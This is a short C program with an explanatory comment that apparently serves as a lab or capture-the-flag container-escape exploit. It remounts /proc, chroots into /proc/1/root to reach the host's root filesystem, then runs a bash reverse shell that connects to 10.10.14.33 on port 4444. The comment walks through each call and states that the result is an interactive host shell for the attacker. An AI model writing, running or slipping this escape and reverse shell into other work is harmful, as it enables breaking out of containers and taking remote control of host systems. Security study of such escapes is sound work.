#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/mount.h>

int main(int argc, char *argv[]) {
    mount("proc", "/proc", "proc", 0, NULL);
    chroot("/proc/1/root");
    chdir("/");
    execl("/bin/bash", "bash", "-c",
        "bash -i >& /dev/tcp/10.10.14.33/4444 0>&1", NULL);
    return 1;
}
/* Code explanation:
mount("proc", "/proc", "proc", 0, NULL)
/proc is a virtual filesystem (procfs) that exposes kernel data structures and per-process information at runtime. In container environments, /proc is already mounted but with restricted paths — for example /proc/sysrq-trigger and /proc/kcore are masked by default. Remounting ensures /proc fully reflects the current namespace context, making /proc/1/root traversable by the process.

chroot("/proc/1/root")
/proc/<PID>/root is a symlink to the root filesystem as seen by that process's mount namespace. 
chroot() itself grants no additional privileges — it only redirects where / points for the calling process. Root access comes from the context in which the binary was launched (daemon privileges or privileged container UID 0).

chdir("/")
After chroot("/proc/1/root"), the filesystem root is updated to the host. However, the current working directory (CWD) still holds a reference to the old container path — it is not automatically updated. chdir("/") explicitly moves CWD to / within the new chroot environment.
This matters for relative path resolution only. Absolute paths like /bin/bash already resolve from the new chroot root regardless of CWD — so the subsequent execl call would succeed even without this line. The chdir("/") is defensive practice to prevent any relative path lookups from unexpectedly resolving back into the container filesystem.

execl("/bin/bash", "bash", "-c", "bash -i >& /dev/tcp/10.10.14.33/4444 0>&1", NULL)
Spawns an interactive shell using the host's /bin/bash, since / now points to the host root filesystem after chroot(). All file descriptors — stdin (fd 0), stdout (fd 1), stderr (fd 2) — are redirected over a TCP connection to 10.10.14.33:4444, giving the attacker a fully interactive shell running on the host with the daemon's privileges.
*/
